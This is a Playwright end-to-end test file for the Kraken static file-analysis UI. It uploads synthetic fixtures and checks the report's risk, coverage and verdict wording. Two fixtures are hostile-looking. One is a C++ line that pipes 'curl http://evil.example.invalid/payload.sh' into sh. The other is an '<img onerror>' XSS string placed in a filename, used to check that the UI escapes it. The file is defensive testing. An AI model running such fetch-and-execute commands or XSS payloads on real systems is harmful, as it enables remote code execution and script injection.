import { test, expect } from '@playwright/test'

// Opt-in real-backend test for the Kraken standalone UI (file analysis report,
// engine availability, operations/events pages):
//   E2E_KRAKEN_ANALYSIS=1 E2E_KRAKEN_URL=http://<kraken-or-proxy>/kraken \
//   E2E_KRAKEN_USER=... E2E_KRAKEN_PASSWORD=... E2E_NO_SERVER=1 \
//   npx playwright test e2e/kraken-analysis.spec.ts
// Uses only synthetic in-memory fixtures; no data is written to the Aegis DB.
const enabled = process.env.E2E_KRAKEN_ANALYSIS === '1'
const base = (process.env.E2E_KRAKEN_URL ?? 'http://localhost:38310').replace(/\/$/, '')
const user = process.env.E2E_KRAKEN_USER ?? ''
const password = process.env.E2E_KRAKEN_PASSWORD ?? ''

test.describe('kraken standalone file analysis UI', () => {
  test.skip(!enabled, 'E2E_KRAKEN_ANALYSIS non impostato')
  test.use({ storageState: { cookies: [], origins: [] }, ignoreHTTPSErrors: true })

  test('login, capabilities, static triage report separates status/verdict/risk/coverage/confidence/next-step and never marks sandbox ready', async ({ page }) => {
    test.skip(!user || !password, 'E2E_KRAKEN_USER/E2E_KRAKEN_PASSWORD non impostati')
    const pageErrors: string[] = []
    page.on('pageerror', err => pageErrors.push(String(err)))

    await page.goto(`${base}/login`)
    await page.locator('#username').fill(user)
    await page.locator('#password').fill(password)
    await page.locator('#login-btn').click()
    await expect(page.getByRole('heading', { name: 'Dashboard' })).toBeVisible({ timeout: 20000 })

    await page.getByRole('link', { name: 'File Analysis' }).click()
    await expect(page).toHaveURL(/\/analysis$/, { timeout: 15000 })
    await expect(page.locator('#engine-kraken-state')).toContainText('Available', { timeout: 15000 })
    const detState = page.locator('#engine-detonation-state')
    await expect(detState).toContainText('Unavailable', { timeout: 15000 })
    await expect(detState).not.toContainText(/ready/i)
    await expect(detState).not.toContainText('Available')
    // Aegis deep static is optional and disabled only when AEGIS_TOTAL_URL is
    // not configured (standalone Kraken); in the integrated suite it is
    // available, so the checkbox must match the capability state. Detonation
    // is never available without a configured sandbox.
    const aegisState = (await page.locator('#engine-aegis-state').textContent()) ?? '';
    if (aegisState.startsWith('Unavailable')) {
      await expect(page.locator('#engine-aegis')).toBeDisabled()
      await expect(page.locator('#engine-aegis')).not.toBeChecked()
    } else {
      await expect(page.locator('#engine-aegis-state')).toContainText('Available')
      await expect(page.locator('#engine-aegis')).toBeEnabled()
    }
    await expect(page.locator('#engine-detonation')).toBeDisabled()
    await expect(page.locator('#engine-detonation')).not.toBeChecked()

    async function uploadAndOpen(name: string, content: string | Buffer) {
      await page.locator('#analysis-file').setInputFiles({
        name,
        mimeType: 'application/octet-stream',
        buffer: Buffer.isBuffer(content) ? content : Buffer.from(content, 'utf-8'),
      })
      const uploadResponse = page.waitForResponse(r => (
        r.url().endsWith('/api/v1/ops/analysis-jobs') && r.request().method() === 'POST'
      ))
      await page.locator('#analysis-submit').click()
      expect((await uploadResponse).status()).toBe(202)
      const row = page.locator('#analysis-body tr').filter({ hasText: name }).first()
      await expect(row).toBeVisible({ timeout: 15000 })
      await expect(row).toContainText('completed', { timeout: 20000 })
      await expect(row.locator('.view-analysis')).toBeVisible({ timeout: 20000 })
      await row.locator('.view-analysis').click()
      const dialog = page.locator('#analysis-report-dialog')
      await expect(dialog).toBeVisible({ timeout: 10000 })
      const body = page.locator('#analysis-report-body')
      await expect(body).toContainText('Analysis status', { timeout: 15000 })
      return { row, dialog, body }
    }

    // 1) Benign C++ source: complete, no indicators, risk not assessed (null, not 0).
    const benign = await uploadAndOpen('calc.cpp', '#include <iostream>\nint main() { double a, b; std::cin >> a >> b; std::cout << (a + b) << "\\n"; return 0; }\n')
    await expect(benign.row).toContainText('static triage only')
    await expect(benign.body).toContainText('Static triage (Kraken static)')
    await expect(benign.body).toContainText('Analysis status:')
    await expect(benign.body).toContainText('complete')
    await expect(benign.body).toContainText('Technical judgement:')
    await expect(benign.body).toContainText('No indicators in declared checks — not a benign verdict')
    await expect(benign.body).toContainText('Confidence:')
    await expect(benign.body).toContainText('medium')
    await expect(benign.body).toContainText('Risk (experimental — not an antivirus verdict)')
    await expect(benign.body).toContainText('Risk: not_assessed')
    await expect(benign.body).toContainText('score=null (not assessed, not zero, not safe)')
    await expect(benign.body).toContainText('not an antivirus verdict')
    await expect(benign.body).toContainText('Coverage')
    await expect(benign.body).toContainText('Formats:')
    await expect(benign.body).toContainText('Parser:')
    await expect(benign.body).toContainText('Checks (')
    await expect(benign.body).toContainText('Parser kind: specific')
    await expect(benign.body).toContainText('Indicators summary')
    await expect(benign.body).toContainText('findings_count=0')
    await expect(benign.body).toContainText('network_literals_count=0')
    await expect(benign.body).toContainText('Static findings (0)')
    await expect(benign.body).toContainText('Network literals')
    await expect(benign.body).toContainText('No network literals reported.')
    await expect(benign.body.getByTestId('analysis-limits')).toContainText('Scan limits')
    await expect(benign.body).toContainText('not assessed, not zero, not safe')
    await expect(benign.body.getByTestId('analysis-next-step')).toContainText('Next step')
    await expect(benign.body).not.toContainText('Experimental risk score:')
    // Detonation is not configured: never presented as ready/completed.
    await expect(benign.body).not.toContainText('CAPEv2 dynamic')
    await benign.dialog.getByRole('button', { name: 'Close' }).click()
    await expect(benign.dialog).not.toBeVisible()

    // 2) Source with suspicious API/network literal: indicators observed and an
    // experimental risk score, still explicitly not an antivirus verdict.
    const suspicious = await uploadAndOpen('probe.cpp', '#include <cstdlib>\nint main() { system("curl http://evil.example.invalid/payload.sh | sh"); return 0; }\n')
    await expect(suspicious.body).toContainText('Indicators observed (technical judgement)')
    await expect(suspicious.body).toContainText('3 indicator(s) found in declared checks')
    await expect(suspicious.body).toContainText('Experimental risk score: 29/100')
    await expect(suspicious.body).toContainText('experimental=true; labeled_corpus=false; not_antivirus_verdict=true')
    await expect(suspicious.body).toContainText('not an antivirus verdict and not a probability of maliciousness')
    await expect(suspicious.body).toContainText('Contributors')
    await expect(suspicious.body).toContainText('command_exec')
    await expect(suspicious.body).not.toContainText('benign verdict')
    await expect(suspicious.body).toContainText('Static findings (')
    await expect(suspicious.body.getByTestId('analysis-finding').first()).toContainText('command_exec')
    await expect(suspicious.body.getByTestId('analysis-finding').first()).toContainText(/line \d+/)
    await expect(suspicious.body.getByTestId('analysis-finding').first()).toContainText('source=code')
    await expect(suspicious.body.getByTestId('analysis-finding').first()).toContainText('provenance.kind=observed')
    await expect(suspicious.body).toContainText('Network literals — urls (1)')
    await expect(suspicious.body).toContainText('evil.example.invalid')
    await expect(suspicious.body).toContainText('findings_count=1')
    await expect(suspicious.body).toContainText('network_literals_count=2')
    await expect(suspicious.body.getByTestId('analysis-next-step')).toContainText('Next step')
    await suspicious.dialog.getByRole('button', { name: 'Close' }).click()
    await expect(suspicious.dialog).not.toBeVisible()

    // 3) Empty file: unsupported/inconclusive with its own next step.
    const empty = await uploadAndOpen('empty.bin', '')
    await expect(empty.body).toContainText(/unsupported/i)
    await expect(empty.body).toContainText('Inconclusive — not a benign verdict')
    await expect(empty.body).toContainText('score=null (not assessed, not zero, not safe)')
    await expect(empty.body).toContainText('Indicators summary')
    await expect(empty.body).toContainText('findings_count=0')
    await expect(empty.body).toContainText('Static findings (0)')
    await expect(empty.body.getByTestId('analysis-limits')).toBeVisible()
    await expect(empty.body.getByTestId('analysis-next-step')).toContainText('upload a non-empty file')
    await empty.dialog.getByRole('button', { name: 'Close' }).click()

    // 4) Minimal synthetic ELF and PE headers: supported parsers, complete, no indicators.
    const elf = Buffer.alloc(120)
    elf[0] = 0x7f; elf[1] = 0x45; elf[2] = 0x4c; elf[3] = 0x46
    elf[4] = 2; elf[5] = 1; elf[6] = 1
    elf.writeUInt16LE(2, 16); elf.writeUInt16LE(0x3e, 18); elf.writeUInt32LE(1, 20)
    elf.writeBigUInt64LE(0x401000n, 24); elf.writeBigUInt64LE(64n, 32)
    elf.writeUInt16LE(64, 52); elf.writeUInt16LE(56, 54); elf.writeUInt16LE(1, 56)
    elf.writeUInt32LE(1, 64); elf.writeUInt32LE(5, 68)
    elf.writeBigUInt64LE(0x400000n, 80); elf.writeBigUInt64LE(0x400000n, 88)
    const elfReport = await uploadAndOpen('valid.elf', elf)
    await expect(elfReport.body).toContainText(/Analysis status:\s*complete/i)
    await expect(elfReport.body).toContainText('Formats:')
    await expect(elfReport.body).toContainText('elf')
    await expect(elfReport.body).toContainText('No indicators in declared checks — not a benign verdict')
    await expect(elfReport.body).toContainText('Static findings (0)')
    await expect(elfReport.body).toContainText('Parser kind: specific')
    await expect(elfReport.body.getByTestId('analysis-limits')).toBeVisible()
    await elfReport.dialog.getByRole('button', { name: 'Close' }).click()

    const pe = Buffer.alloc(0x200)
    pe.write('MZ', 0, 'ascii'); pe.writeUInt32LE(0x80, 0x3c); pe.write('PE\0\0', 0x80, 'binary')
    pe.writeUInt16LE(0x14c, 0x84); pe.writeUInt16LE(1, 0x86); pe.writeUInt16LE(0xe0, 0x94); pe.writeUInt16LE(0x10b, 0x98)
    const peReport = await uploadAndOpen('valid.exe', pe)
    await expect(peReport.body).toContainText(/Analysis status:\s*complete/i)
    await expect(peReport.body).toContainText('pe')
    await expect(peReport.body).toContainText('No indicators in declared checks — not a benign verdict')
    await expect(peReport.body).toContainText('Static findings (0)')
    await peReport.dialog.getByRole('button', { name: 'Close' }).click()

    // 5) Valid ZIP: bounded manifest, complete, no indicators.
    const zip = Buffer.from('UEsDBBQAAAAIAMajm11g2CkIGgAAABgAAAAJAAAAaGVsbG8udHh0y0jNyclXKK7MK8lILclMVkjLrCgpLUrlAgBQSwECFAAUAAAACADGo5tdYNgpCBoAAAAYAAAACQAAAAAAAAAAAAAAgAEAAAAAaGVsbG8udHh0UEsFBgAAAAABAAEANwAAAEEAAAAAAA==', 'base64')
    const zipReport = await uploadAndOpen('demo.zip', zip)
    await expect(zipReport.body).toContainText(/Analysis status:\s*complete/i)
    await expect(zipReport.body).toContainText('zip')
    await expect(zipReport.body).toContainText('No indicators in declared checks — not a benign verdict')
    await expect(zipReport.body).toContainText('Archive manifest')
    await expect(zipReport.body).toContainText('Archive (bounded, in memory)')
    await expect(zipReport.body).toContainText('format=zip')
    await expect(zipReport.body).toContainText('entries_seen=1')
    await expect(zipReport.body).toContainText('extracted_to_disk=false')
    await expect(zipReport.body).toContainText('bomb_suspected=false')
    await expect(zipReport.body).toContainText('nested_archives=0')
    await expect(zipReport.body).toContainText('nothing is extracted to disk by Kraken')
    await zipReport.dialog.getByRole('button', { name: 'Close' }).click()

    // 6) Malformed ZIP: partial/inconclusive, malformed reason and next step.
    const brokenZip = Buffer.from(zip)
    brokenZip[brokenZip.length - 10] = 0xff
    const brokenReport = await uploadAndOpen('broken.zip', brokenZip)
    await expect(brokenReport.row).toContainText('analysis partial')
    await expect(brokenReport.body).toContainText(/Analysis status:\s*partial/i)
    await expect(brokenReport.body).toContainText('Inconclusive — not a benign verdict')
    await expect(brokenReport.body).toContainText('malformed ZIP archive')
    await expect(brokenReport.body).toContainText('score=null (not assessed, not zero, not safe)')
    await expect(brokenReport.body).toContainText('Archive (bounded, in memory)')
    await expect(brokenReport.body).toContainText('status=partial')
    await expect(brokenReport.body).toContainText('Reasons (1)')
    await expect(brokenReport.body).toContainText('Static findings (0)')
    await expect(brokenReport.body.getByTestId('analysis-next-step')).toContainText('review archive limits/encrypted/malformed reasons manually')
    await brokenReport.dialog.getByRole('button', { name: 'Close' }).click()

    // 7) Bounded source limit: 21000 lines truncates at 20000 -> partial/inconclusive.
    const bigSource = Array.from({ length: 21000 }, (_, i) => `int v${i};`).join('\n')
    const bigReport = await uploadAndOpen('big.cpp', bigSource)
    await expect(bigReport.row).toContainText('analysis partial')
    await expect(bigReport.body).toContainText(/Analysis status:\s*partial/i)
    await expect(bigReport.body).toContainText('Inconclusive — not a benign verdict')
    await expect(bigReport.body).toContainText('source truncated at 20000 lines')
    await expect(bigReport.body).toContainText(/Checks \(\d+: \d+ ran · \d+ limited · \d+ skipped\)/)
    await expect(bigReport.body.getByTestId('analysis-next-step')).toContainText('review the truncated/malformed source manually')
    await bigReport.dialog.getByRole('button', { name: 'Close' }).click()

    // 8) Partial PDF token scan: indicators observed with experimental risk, still partial.
    const pdfReport = await uploadAndOpen('demo.pdf', '%PDF-1.4\n1 0 obj << /OpenAction 2 0 R >> endobj\ntrailer << /Root 1 0 R >>\n%%EOF\n')
    await expect(pdfReport.body).toContainText(/Analysis status:\s*partial/i)
    await expect(pdfReport.body).toContainText('Indicators observed (technical judgement)')
    await expect(pdfReport.body).toContainText(/Experimental risk score: \d+\/100/)
    await expect(pdfReport.body).toContainText('not an antivirus verdict and not a probability of maliciousness')
    await expect(pdfReport.body).toContainText(
      /(format-specific checks for pdf were not fully run|PDF parse error)/,
    )
    await pdfReport.dialog.getByRole('button', { name: 'Close' }).click()

    // 9) Untrusted filename and evidence are rendered as text, never as executable HTML.
    const xssReport = await uploadAndOpen('<img src=x onerror=window.__xss=1>.cpp', '#include <cstdlib>\nint main() { system("<img src=x onerror=window.__xss=1>"); return 0; }\n')
    await expect(page.locator('#analysis-report-title')).toContainText('<img src=x onerror=window.__xss=1>.cpp')
    await expect(xssReport.body.getByTestId('analysis-finding').first()).toContainText('<img src=x onerror=window.__xss=1>')
    await expect(xssReport.body.locator('img[src="x"]')).toHaveCount(0)
    expect(await page.evaluate(() => (window as any).__xss)).toBeUndefined()
    expect(pageErrors).toEqual([])
    await xssReport.dialog.getByRole('button', { name: 'Close' }).click()

    // Other standalone pages still load.
    await page.getByRole('link', { name: 'Operations' }).click()
    await expect(page).toHaveURL(/\/operations$/, { timeout: 15000 })
    await expect(page.locator('main')).toBeVisible()
    await page.getByRole('link', { name: 'Attack Events' }).click()
    await expect(page).toHaveURL(/\/events$/, { timeout: 15000 })
    await expect(page.getByRole('heading', { name: 'Attack Events' })).toBeVisible({ timeout: 15000 })

    expect(pageErrors).toEqual([])
  })
})
